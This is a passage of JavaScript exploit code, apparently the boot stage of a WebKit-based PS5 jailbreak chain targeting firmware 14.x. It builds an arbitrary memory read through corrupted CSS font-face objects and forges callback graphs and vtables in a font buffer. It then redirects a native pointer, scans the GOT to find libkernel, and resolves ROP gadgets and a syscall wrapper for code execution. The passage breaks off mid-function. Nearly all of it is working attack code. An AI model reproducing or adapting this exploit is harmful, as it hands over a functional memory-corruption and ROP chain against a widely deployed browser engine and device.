// Fast path: original boot is preserved in boot.original.js.
// Set PS5_FAST_BOOT so shared helpers can skip diagnostic-only work.
window.__PS5_FAST_BOOT = true;

// Inlined from src/poc/payload.js to avoid the dynamic load on the boot path.
function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function poc_call(address, args = []) {
  return { address: address, args: args };
}
function poc_notify(request) {
  return poc_call(native_context.targets.notify_fn, [0, request, 0xc30, 0]);
}
function poc_run() {
  return [poc_syscall(SYSCALL.lseek, [0x7fffffff, 0x1000, 0])];
}
//#region map
const STAGE_SIZE = 0x20000;
const STAGE_K = 0x300;
const STAGE_MARK = 0x280;
const STAGE_MARK_STRIDE = 0x20;
const CAPTURE_MARK = STAGE_MARK + 2 * STAGE_MARK_STRIDE;
const STAGE_NONCE = 0x2d0;
const STAGE_READ_TEST = 0x8000;
const READ_CHUNK_SIZE = 0x100;
const RESULT_OFF = 0xc000;
const STAGE_GRAPH = 0x2000;
//#endregion

//#region state
let arw_handoff = null;

let read_chunk_size = 16;

let stage_raw = null;
let stage_view = null;
let stage_face = null;
let stage_set = null;
let target_added = false;
let stage_added = false;
let graph_snapshot = null;
let native_context = null;
let restore_cf_clients = null;
//#endregion

//#region fixture
const STAGE_SIGNATURE = [0x53353450, 0x31454754, 0x4b52414d, 0x21524552];

const STAGE_FONT_B64 =
  'AAEAAAAOAIAAAwBgR0RFRgARAAIAAATYAAAAFkdQT1NEdkx1AAAE8AAAACBHU1VCkxWCFgAABRAAAAA2T1MvMnroW/AAAAJgAAAAYGNtYXAADACVAAACwAAAADRnYXNwABgACQAABMgAAAAQZ2x5ZszZhHcAAADsAAAA5GhlYWT0p6kkAAAB+AAAADZoaGVhDksGBQAAAjwAAAAkaG10eAjqAEgAAAIwAAAACmxvY2EAKQByAAAB8AAAAAhtYXhwAGAB4QAAAdAAAAAgbmFtZSNtOqgAAAL0AAABsnBvc3T/wACWAAAEqAAAACAAAgAEAAAFUgWBAAcAFAAAIQMhAyMBMwkBLgMnDgMHAyEEj6H9fqLGAj/ZAjb9rhAdFg8BAg4XHQ+0Ag8BnP5kBYH6fwQCKFJDLQUFLkRSKP4xAAMAqAAABOoFgQAWACEALgAAARQOAiMhESEyHgIVFA4CBx4DATQmIyERITI+AhM0LgIjIREhMj4CBOpUjrxo/cQCAHW4gEMhQ2VDVYNYLv7unJT+vwFBVHRIIFExXIFQ/pwBc0l7WTIBjWuXXywFgSdUgVo7aFU9Dwo6WncCQnJi/kIhPVb9vkNePBz+BBg8ZAAAAQAAAAMBUgBUAIwABQABAAAAAAAAAAAAAAAAAAMAAgAAAAAAKQByAAEAAAABEevKH+a6Xw889QAfCAAAAAAAvxr/gAAAAADPkk3h/mD9kwhnB0gAAAAIAAIAAAAAAAAC7ABEBVYABACoAAAAAQAABz7+TgBDCMD+YP70CGcAAQAAAAAAAAAAAAAAAAAAAAIAAwS4AZAABQAABZoFMwAAARsFmgUzAAAD0QBmAhIIBQILBgQCAgICAgQAAAABAAAAAAAAAAAAAAAAMUFTQwBAAEEAQgXT/lEBMwc+AbIAAAABAAAAAAQ6BYEAAAAgAAIAAAACAAAAAwAAABQAAwABAAAAFAAEACAAAAAEAAQAAQAAAEL//wAAAEH////AAAEAAAAAAAAABwBaAAMAAQQJAAAAwAAAAAMAAQQJAAEAHgDAAAMAAQQJAAIADgDeAAMAAQQJAAMANADsAAMAAQQJAAQAHgDAAAMAAQQJAAUAHAEgAAMAAQQJAAYAHAE8AEMAbwBwAHkAcgBpAGcAaAB0ACAAKABjACkAIAAyADAAMAA3ACAAUgBlAGQAIABIAGEAdAAsACAASQBuAGMALgAgAEEAbABsACAAcgBpAGcAaAB0AHMAIAByAGUAcwBlAHIAdgBlAGQALgAgAEwASQBCAEUAUgBBAFQASQBPAE4AIABpAHMAIABhACAAdAByAGEAZABlAG0AYQByAGsAIABvAGYAIABSAGUAZAAgAEgAYQB0ACwAIABJAG4AYwAuAEwAaQBiAGUAcgBhAHQAaQBvAG4AIABTAGEAbgBzAFIAZQBnAHUAbABhAHIAQQBzAGMAZQBuAGQAZQByACAALQAgAEwAaQBiAGUAcgBhAHQAaQBvAG4AIABTAGEAbgBzAFYAZQByAHMAaQBvAG4AIAAxAC4AMAA3AC4ANABMAGkAYgBlAHIAYQB0AGkAbwBuAFMAYQBuAHMAAAADAAAAAAAA/70AlgAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAwAIAAIAEQAB//8AAwABAAAADAAAAAAAAAABAAEAAgABAAEAAAABAAAACgAcAB4AAURGTFQACAAEAAAAAP//AAAAAAAAAAEAAAAKADIANAAEREZMVAAaY3lybAAkZ3JlawAkbGF0bgAkAAQAAAAA//8AAAAAAAAAAAAAAAA=';
//#endregion

//#region view
function read_memory(address, length, label) {
  if (!arw_handoff) throw new Error('ARW handoff is not ready');

  const addr = to_number(address);
  const size = to_number(length);
  if (addr <= 0) throw new RangeError('invalid read address');
  if (size <= 0 || size > 0x10000) throw new RangeError('invalid read length: ' + length);

  const snapshot = snapshot_carrier();
  let decoded = null;
  try {
    pack_read_graph(arw_handoff.backing, addr, size);
    const before = snapshot_carrier();
    decoded = decode_css_string(String(target.display));
    const after = snapshot_carrier();
    if (!decoded || decoded.length !== size) throw new Error(label + '_DECODE_' + (decoded ? decoded.length : -1));
    if (!only_packed_v_cached_bit_changed(before, after)) throw new Error(label + '_CACHE_TRANSITION');
  } finally {
    restore_carrier(snapshot);
  }
  if (!carrier_matches(snapshot)) throw new Error(label + '_RESTORE');
  return decoded;
}

function read_pointer(address, label) {
  return read_qword(read_memory(address, 8, label), 0);
}

function stage_write32(view, offset, value) {
  view.setUint32(offset, value >>> 0, true);
}

function stage_write64(view, offset, value) {
  const packed = BigInt.asUintN(64, to_bigint(value));
  stage_write32(view, offset, Number(packed & 0xffffffffn));
  stage_write32(view, offset + 4, Number(packed >> 32n));
}
//#endregion

//#region graph
function pack_callback_graph(base, property_pointer, module, callable) {
  for (let i = 0; i < 192; ++i) {
    winner_view[i] = 0;
  }
  const client = base + 0x18;
  const outer_bucket = base + 0x3c;
  const wrapper = base + 0x80;
  const observer_bucket = base + 0xa8;
  const observer_impl = base + 0xb0;
  put32(winner_view, 0, 0x100);
  put64(winner_view, 8, property_pointer);
  put64(winner_view, 16, 0);
  put64(winner_view, 0x18, module + impl.wk_fake_client_vtable);
  put64(winner_view, 0x28, 0x100);
  put32(winner_view, 0x30, 1);
  put32(winner_view, 0x34, 0);
  put32(winner_view, 0x38, 1);
  put64(winner_view, 0x3c, wrapper);
  put64(winner_view, 0x50, 0);
  put64(winner_view, 0x58, outer_bucket);
  put32(winner_view, 0x60, 0);
  put32(winner_view, 0x64, 512);
  put64(winner_view, 0x70, observer_bucket);
  put32(winner_view, 0x78, 0);
  put32(winner_view, 0x7c, 512);
  put64(winner_view, 0x80, 0x100);
  put64(winner_view, 0x88, client);
  put32(winner_view, 0x98, 0);
  put32(winner_view, 0x9c, 1);
  put32(winner_view, 0xa0, 0);
  put32(winner_view, 0xa4, 1);
  put64(winner_view, 0xa8, observer_impl);
  put64(winner_view, 0xb0, callable - 1);
  put64(winner_view, 0xb8, observer_bucket);
}

// Same callback graph as pack_callback_graph, written into the stage ArrayBuffer at
// stage_offset. The fontRanges entry has no writable alias to the CSSFontFace object, so the
// graph lives in the stage (real memory via stage_view) and CF+0x58 is redirected to it.
function pack_callback_graph_stage(stage_offset, base, property_pointer, module, callable) {
  for (let i = 0; i < 192; ++i) stage_view.setUint8(stage_offset + i, 0);
  const W32 = (off, v) => stage_write32(stage_view, stage_offset + off, v);
  const W64 = (off, v) => stage_write64(stage_view, stage_offset + off, v);
  const client = base + 0x18;
  const outer_bucket = base + 0x3c;
  const wrapper = base + 0x80;
  const observer_bucket = base + 0xa8;
  const observer_impl = base + 0xb0;
  W32(0, 0x100);
  W64(8, property_pointer);
  W64(0x10, 0);
  W64(0x18, module + impl.wk_fake_client_vtable);
  if (impl.firmware === '14.40' || impl.firmware === '14.42') W64(0x20, wrapper);
  W64(0x28, 0x100);
  W32(0x30, 1);
  W32(0x34, 0);
  W32(0x38, 1);
  W64(0x3c, wrapper);
  W64(0x50, 0);
  W64(0x58, outer_bucket);
  W32(0x60, 0);
  W32(0x64, 512);
  W64(0x70, observer_bucket);
  W32(0x78, 0);
  W32(0x7c, 512);
  W64(0x80, 0x100);
  W64(0x88, client);
  W32(0x98, 0);
  W32(0x9c, 1);
  W32(0xa0, 0);
  W32(0xa4, 1);
  W64(0xa8, observer_impl);
  W64(0xb0, callable - 1);
  W64(0xb8, observer_bucket);
}
//#endregion

//#region locate
function locate_stage(module, consumer_table, target_backing) {
  const header = read_memory(consumer_table - 16, 16, 'CLIENT_TABLE_HEADER');
  const key_count = read_uint32(header, 4);
  const table_size = read_uint32(header, 12);
  if (key_count < 1 || key_count > 8 || table_size < 2 || table_size > 256 || table_size & (table_size - 1)) throw new Error('CLIENT_TABLE_META');

  const buckets = read_memory(consumer_table, table_size * 8, 'CLIENT_TABLE_BUCKETS');
  let set_object = 0;
  let stage_face_native = 0;
  let stage_backing_found = 0;
  let fallback_set = 0;
  let fallback_face = 0;
  let candidate_vptr = 0;
  const expected_signature = stage_raw.slice(0x300, 0x310);
  const diag = [];

  function try_face(candidate_set, face) {
    if (!is_heap_pointer(face)) return 0;
    const sv = read_memory(face + 0x48, 16, 'STAGE_SOURCES_VECTOR_CAND');
    const sp = read_qword(sv, 0);
    const ss = read_uint32(sv, 12);
    if (!is_heap_pointer(sp) || ss < 1) return 0;
    const source = read_pointer(sp, 'STAGE_SOURCE0_CAND');
    if (!is_heap_pointer(source)) return 0;
    const native_view = read_pointer(source + 0x30, 'STAGE_VIEW_CAND');
    if (!is_heap_pointer(native_view)) return 0;
    const vm = read_memory(native_view + 0x10, 16, 'STAGE_VIEW_META_CAND');
    const bl = read_qword(vm, 0);
    const sb = read_qword(vm, 8);
    if (bl !== stage_raw.byteLength || !is_heap_pointer(sb)) return 0;
    const sig = read_memory(sb + 0x300, 16, 'STAGE_SIGNATURE_CAND');
    if (!bytes_equal(sig, expected_signature)) return 0;
    set_object = candidate_set;
    stage_face_native = face;
    stage_backing_found = sb;
    return sb;
  }

  for (let i = 0; i < table_size && !set_object; ++i) {
    const bucket_impl = read_qword(buckets, i * 8);
    if (!is_heap_pointer(bucket_impl)) continue;
    const candidate = read_pointer(bucket_impl + 8, 'CLIENT_SET_PTR');
    if (!is_heap_pointer(candidate)) continue;
    candidate_vptr = read_pointer(candidate, 'CLIENT_SET_VPTR');
    if (diag.length < 8) diag.push(`i${i}:set=0x${hex64(candidate)}:vptr=0x${hex64(candidate_vptr)}`);
    // Only CSSFontFaceSet clients have the faces vector at +0x18; FontFace wrappers are also
    // clients but their +0x18 is unrelated. Use the measured 14.20 CSSFontFaceSet vtable.
    if (candidate_vptr !== module + impl.wk_fake_client_vtable) continue;

    const vector = read_memory(candidate + 0x18, 16, 'CLIENT_SET_FACES_VECTOR');
    const faces_buffer = read_qword(vector, 0);
    const capacity = read_uint32(vector, 8);
    const size = read_uint32(vector, 12);
    if (diag.length < 8) diag.push(`i${i}:vec=0x${hex64(faces_buffer)}:cap=${capacity}:sz=${size}`);
    if (!is_heap_pointer(faces_buffer) || size < 1 || size > 64) continue;

    const scan_count = Math.min(size, 24);
    const faces = read_memory(faces_buffer, scan_count * 8, 'CLIENT_SET_FACE_LIST');
    let found = 0;
    for (let fi = 0; fi < scan_count && !found; ++fi) {
      const face = read_qword(faces, fi * 8);
      if (!is_heap_pointer(face)) continue;
      if (face === target_backing) {
        if (!fallback_set) fallback_set = candidate;
        if (!fallback_face && scan_count > 1) {
          const other = read_qword(faces, ((fi + 1) % scan_count) * 8);
          if (is_heap_pointer(other) && other !== target_backing) fallback_face = other;
        }
        continue;
      }
      if (try_face(candidate, face)) {
        found = 1;
        break;
      }
      if (!fallback_set) {
        fallback_set = candidate;
        fallback_face = face;
      }
    }
    if (found) break;
  }

  if (!set_object && fallback_set) {
    set_object = fallback_set;
    stage_face_native = fallback_face;
  }
  if (!set_object) {
    if (diag.length) {
      beacon('LOCATE-FAIL', diag.join('|'));
      flush_beacons();
    }
    throw new Error('SET_CLIENT_NOT_FOUND');
  }
  if (!is_heap_pointer(stage_face_native)) throw new Error('STAGE_FACE_MISSING');

  const sources_vector = read_memory(stage_face_native + 0x48, 16, 'STAGE_SOURCES_VECTOR');
  const sources = read_qword(sources_vector, 0);
  const sources_size = read_uint32(sources_vector, 12);
  if (!is_heap_pointer(sources) || sources_size < 1) throw new Error('STAGE_SOURCES');

  const source = read_pointer(sources, 'STAGE_SOURCE0');
  if (!is_heap_pointer(source)) throw new Error('STAGE_SOURCE0_SHAPE');

  const native_view = read_pointer(source + 0x30, 'STAGE_VIEW');
  if (!is_heap_pointer(native_view)) throw new Error('STAGE_VIEW_SHAPE');

  const view_meta = read_memory(native_view + 0x10, 16, 'STAGE_VIEW_META');
  const byte_length = read_qword(view_meta, 0);
  const stage_backing = read_qword(view_meta, 8);
  if (byte_length !== stage_raw.byteLength || !is_heap_pointer(stage_backing)) throw new Error('STAGE_VIEW_META_SHAPE');

  const signature = read_memory(stage_backing + 0x300, 16, 'STAGE_SIGNATURE');
  const expected = stage_raw.slice(0x300, 0x310);
  if (!bytes_equal(signature, expected)) throw new Error('STAGE_SIGNATURE_MISMATCH');

  return { set_object, face: stage_face_native, backing: stage_backing };
}
//#endregion

//#region kernel
function read_client_module() {
  const client_bytes = read_memory(arw_handoff.weak_face, 32, 'FONTFACE_CLIENT32');
  const client_address_point = read_qword(client_bytes, 0);
  const read_backing = read_qword(client_bytes, 16);
  const read_promise = read_qword(client_bytes, 24);
  const module = client_address_point - impl.wk_client_ap;
  if (!is_module_base(module) || read_backing !== arw_handoff.backing || read_promise !== arw_handoff.loaded_promise)
    throw new Error('FONTFACE_CLIENT_SHAPE');
  return module;
}

// GOT start: VT (module+0x71a08f0) + 0x1cf000 (claim #384).
// 14.00: derived from the verified 14.00 GOT entries — wk_errno_got 0x3352240
// sits at GOT+0x2950 and wk_strerror_got 0x3352260 at GOT+0x2970 in the
// 14.22-era slot layout -> GOT base = 0x3352240 - 0x2950 = 0x334f8f0.
const GOT_FW = (typeof impl !== 'undefined' && 'firmware' in impl) ? String(impl.firmware) : '14.22';
const GOT_OFFSET = (GOT_FW === '14.00' || GOT_FW === '14.10') ? 0x334f8f0 : (GOT_FW === '14.40' || GOT_FW === '14.42') ? 0x3367a70 : 0x736f8f0;
const GOT_SCAN_SLOTS = 8192;
// Module-relative text end must cover the biased 14.10 tail gadget at 0x6ad81fb.
const TEXT_END = 0x6ae0000;
const IMAGE_END = 0x8000000;

function read_got_values(module) {
  const values = new Array(GOT_SCAN_SLOTS).fill(0);
  // Only three GOT pages are needed: longjmp @0x2828 (page 0x2000),
  // setjmp @0x3e38 plus the libkernel import cluster @0x3d00..0x3e08
  // (page 0x3000), and the WebKitRequirements marker @0x46f8 (page 0x4000).
  // Scanning all 16 pages was unstable on the console and often died mid-scan.
  for (const pageOff of [0x2000, 0x3000, 0x4000]) {
    const page = read_memory(module + GOT_OFFSET + pageOff, 4096, 'GOT_SCAN_' + hex32(pageOff));
    const slotBase = pageOff / 8;
    for (let i = 0; i < 512; i++) values[slotBase + i] = read_qword(page, i * 8);
  }
  return values;
}

function find_libkernel_syscall_gadget(module, values, in_lib) {
  const inWk = (value) => value >= module && value < module + IMAGE_END;
  const reqValue = values[0x46f8 / 8]; // libSceNKWebKitRequirements slot, NOT libkernel (#590)
  const seen = new Set();
  const entries = [];
  for (let slot = 0; slot < values.length; slot++) {
    const value = values[slot];
    if (!in_lib(value) || inWk(value) || seen.has(value)) continue;
    seen.add(value);
    entries.push({ slot, value });
  }
  entries.sort((a, b) => a.value - b.value);

  const clusters = [];
  let current = null;
  for (const entry of entries) {
    if (!current || entry.value - current.max > 0x40000) {
      current = { entries: [], min: entry.value, max: entry.value };
      clusters.push(current);
    }
    current.entries.push(entry);
    if (entry.value > current.max) current.max = entry.value;
  }

  // The 14.20 libkernel import cluster is boot-stable: 31 functions over a 0x478e0 span
  // (libkernel text is ~0x49000). Exclude the Requirements cluster that owns GOT slot 0x46f8.
  let best = null;
  let bestScore = Infinity;
  for (const cluster of clusters) {
    const span = cluster.max - cluster.min;
    if (cluster.entries.length < 10 || cluster.entries.length > 70) continue;
    if (span < 0x40000 || span > 0x50000) continue;
    if (cluster.entries.some((entry) => entry.value === reqValue)) continue;
    const score = Math.abs(span - 0x478e0) + Math.abs(cluster.entries.length - 31) * 0x100;
    if (score < bestScore) {
      bestScore = score;
      best = cluster;
    }
  }
  if (!best) {
    const summary = clusters
      .slice(0, 8)
      .map((cluster) => `n${cluster.entries.length}:span=0x${hex32(cluster.max - cluster.min)}`)
      .join(',');
    throw new Error('LK_CLUSTER|' + summary);
  }
  const entry = best.entries[0];
  return {
    entry,
    min: best.min,
    max: best.max,
    span: best.max - best.min,
    count: best.entries.length,
    entries: best.entries,
    syscall_gadget: entry.value + 7,
  };
}

function resolve_kernel(module) {
  const in_text = (value) => value >= module && value < module + TEXT_END;
  const in_image = (value) => value >= module && value < module + IMAGE_END;
  const in_lib = (value) => value >= 0x800000000 && value < 0x900000000;

  const gadget = (rva) => {
    const address = module + rva;
    if (!in_text(address)) throw new Error('GADGET_RANGE');
    return address;
  };
  const capture_target = gadget(impl.wk_capture);
  const ret_gadget = gadget(impl.wk_ret);
  const ap = module + impl.wk_function_ap;
  const slot2 = module + impl.wk_function_slot2;
  const vs = read_memory(ap, 24, 'ROUNDTRIP_VTABLE24');
  const v0 = read_qword(vs, 0);
  const v1 = read_qword(vs, 8);
  const v2 = read_qword(vs, 16);
  const exact = in_text(v0) && in_text(v1) && v2 === slot2;
  beacon(
    'ROUNDTRIP_GATE',
    `ap=0x${hex64(ap)}|v0=0x${hex64(v0)}|v1=0x${hex64(v1)}|slot2=0x${hex64(v2)}|expect2=0x${hex64(slot2)}|capture=0x${hex64(capture_target)}|pivot=0x${hex64(module + impl.wk_pivot)}|exact=${exact ? 1 : 0}`,
  );
  if (!exact) throw new Error('RETAIL_ROUNDTRIP_SHAPE');

  // The 13.00/14.10 GOT layout has special imports (errno, close, getpid,
  // clock_gettime, sleep) at low slots, and setjmp/longjmp near the libc
  // cluster. Read the low, errno/longjmp and setjmp pages to identify the
  // real libkernel cluster; the previous 0x3d00..0x3e08 list is libc (it sits
  // beside setjmp in libSceLibcInternal).
  const gotPage0 = read_memory(module + GOT_OFFSET + 0x0000, 4096, 'GOT_PAGE0');
  const gotPage2 = read_memory(module + GOT_OFFSET + 0x2000, 4096, 'GOT_PAGE2');
  const gotPage3 = read_memory(module + GOT_OFFSET + 0x3000, 4096, 'GOT_PAGE3');
  // 14.00: measured on retail 14.00 (2026-12-22) — setjmp/longjmp slots are
  // shifted -0x70 from the 14.22 positions (0x3dc8/0x27b8); the value delta
  // stays exactly 0x50 and both sit in the same libcInternal region as
  // strerror. Found by scanning all external GOT values for delta-0x50 pairs.
  const LJ_SETJMP_OFF = (GOT_FW === '14.00' || GOT_FW === '14.10') ? 0x3dc8 : (GOT_FW === '14.40' || GOT_FW === '14.42') ? 0x3de0 : 0x3e38;
  const LJ_LONGJMP_OFF = (GOT_FW === '14.00' || GOT_FW === '14.10') ? 0x27b8 : (GOT_FW === '14.40' || GOT_FW === '14.42') ? 0x27b0 : 0x2828;
  const setjmp_fn = read_qword(gotPage3, LJ_SETJMP_OFF - 0x3000);
  const longjmp_fn = read_qword(gotPage2, LJ_LONGJMP_OFF - 0x2000);
  const errno_ptr = read_qword(gotPage2, 0x2950 - 0x2000);
  const strerror_ptr = read_qword(gotPage2, 0x2970 - 0x2000);
  // 13.00 GOT[1231]=memcpy; shifted +1323 -> slot 2554 = offset 0x4FD0.
  const memcpy_ptr = read_qword(read_memory(module + GOT_OFFSET + 0x4FD0, 8, 'GOT_MEMCPY'), 0);
  beacon(
    'MEMCPY-GOT',
    `ptr=0x${hex64(memcpy_ptr)}|inlib=${in_lib(memcpy_ptr) ? 1 : 0}|setjmp=0x${hex64(setjmp_fn)}|diff=0x${hex64(memcpy_ptr - setjmp_fn)}`,
  );
  const lowSlot = (idx) => {
    const off = idx * 8;
    if (off < 0x1000) return read_qword(gotPage0, off);
    if (off >= 0x2000 && off < 0x3000) return read_qword(gotPage2, off - 0x2000);
    if (off >= 0x3000 && off < 0x4000) return read_qword(gotPage3, off - 0x3000);
    return 0;
  };
  const allExternal = [];
  const collectPage = (page, base) => {
    for (let i = 0; i < 512; i++) {
      const value = read_qword(page, i * 8);
      // Exclude only the actual WebKit image, not the whole 128MB span: another
      // library (libkernel) can be mapped numerically inside that span.
      if (in_lib(value) && !(value >= module + 0x4000000 && value < module + 0x7380000)) {
        allExternal.push({ slot: base + i * 8, value });
      }
    }
  };
  collectPage(gotPage0, 0x0000);
  collectPage(gotPage2, 0x2000);
  collectPage(gotPage3, 0x3000);
  allExternal.sort((a, b) => a.value - b.value);
  const clusterAround = (slotOffset) => {
    const idx = allExternal.findIndex((e) => e.slot === slotOffset);
    if (idx < 0) return [];
    let lo = idx;
    let hi = idx;
    while (lo > 0 && allExternal[lo].value - allExternal[lo - 1].value <= 0x40000) lo--;
    while (hi + 1 < allExternal.length && allExternal[hi + 1].value - allExternal[hi].value <= 0x40000) hi++;
    return allExternal.slice(lo, hi + 1);
  };
  const cluster14 = clusterAround(14 * 8);
  const clusterErrno = clusterAround(0x2950);
  const lkEntries = clusterErrno.length ? clusterErrno : cluster14;
  const lk_entry = lkEntries.length ? lkEntries[0].value : 0;
  const lj_delta = longjmp_fn - setjmp_fn;
  beacon(
    'LK-TARGETED',
    `errno=0x${hex64(errno_ptr)}|str=0x${hex64(strerror_ptr)}|c14=${cluster14.length}|cE=${clusterErrno.length}|n=${lkEntries.length}|first=0x${hex64(lk_entry)}|last=0x${hex64(lkEntries.length ? lkEntries[lkEntries.length - 1].value : 0)}|setjmp=0x${hex64(setjmp_fn)}|longjmp=0x${hex64(longjmp_fn)}|delta=0x${hex64(lj_delta)}`,
  );
  beacon(
    'GOT-SLOTS',
    `s12=0x${hex64(lowSlot(12))}|s14=0x${hex64(lowSlot(14))}|s16=0x${hex64(lowSlot(16))}|s20=0x${hex64(lowSlot(20))}|s336=0x${hex64(lowSlot(336))}|s392=0x${hex64(lowSlot(392))}`,
  );
  for (let i = 0; i < lkEntries.length; i += 12) {
    beacon(
      'GOT-CL' + (i / 12),
      lkEntries.slice(i, i + 12).map((e) => `0x${e.slot.toString(16)}@0x${hex64(e.value)}`).join(','),
    );
  }
  if (!in_lib(setjmp_fn) || !in_lib(longjmp_fn) || lj_delta !== 0x50) throw new Error('LJ_PAIR');
  flush_beacons();
  return {
    // Lowest libkernel text pointer in the import cluster:
    syscall_wrapper: lk_entry + 7,
    lkEntries,
    // No trusted 14.20 errno/notify symbols yet; userland helpers must not call these until measured.
    errno_fn: 0,
    notify_fn: 0,
    libc_strerror: 0,
    setjmp_fn,
    longjmp_fn,
    capture_target,
    ret: ret_gadget,
    ap,
    pivot_target: gadget(impl.wk_pivot),
    pop_rax: gadget(impl.wk_pop_rax_ret),
    pop_rdi: gadget(impl.wk_pop_rdi_ret),
    pop_rsi: gadget(impl.wk_pop_rsi_ret),
    pop_rdx: gadget(impl.wk_pop_rdx_ret),
    pop_rcx: gadget(impl.wk_pop_rcx_ret),
    pop_r8: gadget(impl.wk_pop_r8_ret),
    pop_r9: gadget(impl.wk_pop_r9_ret),
    store_rax: gadget(impl.wk_store_rax_ret),
    pop_rsp: gadget(impl.wk_pop_rsp_ret),
    memcpy_ptr,
  };
}
//#endregion

//#region pivot
function assert_handoff(handoff) {
  if (!handoff || typeof handoff !== 'object') throw new TypeError('invalid ARW handoff');

  const fields = ['backing', 'weak_face', 'loaded_promise', 'packed_properties', 'family_name', 'properties_context'];
  for (const field of fields) {
    if (handoff[field] === undefined || handoff[field] === null) throw new TypeError('missing ARW handoff field: ' + field);
  }
  if (!Number.isSafeInteger(handoff.backing) || handoff.backing <= 0) throw new TypeError('invalid stage backing');
}

function disarm_stage() {
  if (!stage_view || !native_context) return;
  stage_write64(stage_view, STAGE_K + 8, 0);
  stage_write64(stage_view, STAGE_K + 16, native_context.targets.ret);
}

async function boot_native_stage(handoff) {
  assert_handoff(handoff);
  arw_handoff = handoff;
  native_context = null;
  heap_top = HEAP_OFFSET;
  adjust_toggle = 0;
  stage_raw = null;
  stage_view = null;
  stage_face = null;
  stage_set = font_sets[1];
  target_added = false;
  stage_added = false;
  graph_snapshot = null;
  restore_cf_clients = () => {};

  const previous_checkpoint = checkpoint_read_history();
  if (previous_checkpoint) {
    beacon('CP-REPLAY', previous_checkpoint);
    flush_beacons();
  }

  try {
    // payload.js helpers are inlined above in the fast path.
    const module = read_client_module();

    beacon(
      'READER',
      `client=0x${hex64(arw_handoff.weak_face)}|backing=0x${hex64(arw_handoff.backing)}|module=0x${hex64(module)}|targets=1|restored=1|xomSkipped=1`,
    );

    const font_binary = atob(STAGE_FONT_B64);
    if (font_binary.length === 0 || font_binary.length > STAGE_SIZE) throw new Error('STAGE_FIXTURE_LENGTH_' + font_binary.length);
    stage_raw = new Uint8Array(STAGE_SIZE);
    for (let i = 0; i < font_binary.length; ++i) {
      stage_raw[i] = font_binary.charCodeAt(i) & 255;
    }
    if (stage_raw[0] !== 0 || stage_raw[1] !== 1 || stage_raw[2] !== 0 || stage_raw[3] !== 0) throw new Error('STAGE_FIXTURE');
    stage_view = new DataView(stage_raw.buffer);
    for (let sig_index = 0; sig_index < STAGE_SIGNATURE.length; sig_index++) {
      stage_write32(stage_view, STAGE_K + sig_index * 4, STAGE_SIGNATURE[sig_index]);
    }
    const nonce = ((((Date.now() ^ Math.floor(Math.random() * 0x7fffffff)) >>> 0) | 1) >>> 0);
    stage_write32(stage_view, STAGE_NONCE, nonce);
    stage_face = new FontFace('p1245_stage', stage_raw.buffer, { style: 'normal', weight: '400' });
    stage_set.add(stage_face);
    stage_added = stage_set.has(stage_face) === true;
    if (!stage_added) throw new Error('STAGE_SET_ADD');

    arw_handoff.properties_context.setLineDash(FAKE_PROPERTIES);
    configure_map_face(arw_handoff.packed_properties);
    target.family = arw_handoff.family_name;
    if (String(target.family) !== arw_handoff.family_name) throw new Error('STAGE_TARGET_FAMILY');
    stage_set.add(target);
    target_added = stage_set.has(target) === true;
    if (!target_added) throw new Error('STAGE_TARGET_ADD');
    const consumer_table = read_qword(winner_view, TABLE_OFFSET);
    const consumer_op = read_uint32(winner_view, OP_COUNT_OFFSET);
    const consumer_max = read_uint32(winner_view, MAX_OP_OFFSET);
    if (!is_heap_pointer(consumer_table) || consumer_op !== 1 || consumer_max !== 512) throw new Error('STAGE_CONSUMER_META');
    const stage = locate_stage(module, consumer_table, arw_handoff.backing);
    beacon(
      'STAGE_LOCATED',
      `table=0x${hex64(consumer_table)}|op=${consumer_op}|max=${consumer_max}|set=0x${hex64(stage.set_object)}|face=0x${hex64(stage.face)}|backing=0x${hex64(stage.backing)}|signature=1`,
    );

    const seen = read_uint32(read_memory(stage.backing + STAGE_NONCE, 4, 'STAGE_ALIAS'), 0);
    if (seen !== nonce) throw new Error('STAGE_ALIAS');

    const pattern = new Uint8Array(READ_CHUNK_SIZE);
    for (let i = 0; i < pattern.length; i++) {
      pattern[i] = (i * 7 + 3) & 0xff || 0xff;
      stage_view.setUint8(STAGE_READ_TEST + i, pattern[i]);
    }
    try {
      const chunk = read_memory(stage.backing + STAGE_READ_TEST, READ_CHUNK_SIZE, 'READ_CHUNK');
      let ok = chunk.length === READ_CHUNK_SIZE;
      for (let i = 0; ok && i < pattern.length; i++) {
        if (chunk[i] !== pattern[i]) ok = false;
      }
      read_chunk_size = ok ? READ_CHUNK_SIZE : 16;
    } catch (ignore_chunk) {
      read_chunk_size = 16;
    }

    const targets = resolve_kernel(module);

    const capture_target = targets.capture_target;

    if (stage_set.delete(target) !== true || stage_set.has(target) === true) throw new Error('STAGE_TARGET_DETACH');
    target_added = false;
    graph_snapshot = snapshot_carrier();
    const callable = stage.backing + STAGE_K;
    native_context = { module, stage, targets, callable };

    // winner_view is a detached array in this entry, so the fake graph is written into the stage
    // ArrayBuffer and the real CSSFontFace m_clients table pointer (CF+0x58) is redirected to it
    // with P45 writes. The last pointer write's `to` collateral clobbers CF+0x60..0x63; one pair
    // write restores opCount and maxOperationCount.
    const graph_base = stage.backing + STAGE_GRAPH;
    const cf = arw_handoff.backing;
    const cf_lo = cf % 4294967296;
    const cf_hi = Math.floor(cf / 4294967296);
    const cf_clients = read_memory(cf + 0x58, 16, 'CF_CLIENTS');
    const cf_table_orig = read_qword(cf_clients, 0);
    const cf_op_orig = read_uint32(cf_clients, 8);
    const cf_max_orig = read_uint32(cf_clients, 12);
    if (cf_op_orig > cf_max_orig) throw new Error('CF_CLIENTS_COUNTS');
    const cf_ptr_addr = cf + 0x58;
    const cf_ptr_lo = cf_ptr_addr % 4294967296;
    const cf_ptr_hi = Math.floor(cf_ptr_addr / 4294967296);
    const graph_ptr = graph_base + 0x3c;
    fr_sync_write_pointer(cf_ptr_lo, cf_ptr_hi, graph_ptr % 4294967296, Math.floor(graph_ptr / 4294967296), 'CF-CLIENTS');
    const counts_addr = cf + 0x60;
    const counts_lo = counts_addr % 4294967296;
    const counts_hi = Math.floor(counts_addr / 4294967296);
    fr_sync_write_pair(counts_lo, counts_hi, cf_op_orig, cf_max_orig, 'CF-COUNTS');
    // Self-test of the P45 write at the same cycle depth: write a pair into the stage buffer and
    // read it directly from stage_view (no P45 read involved).
    const wtest_addr = stage.backing + STAGE_GRAPH + 0x100;
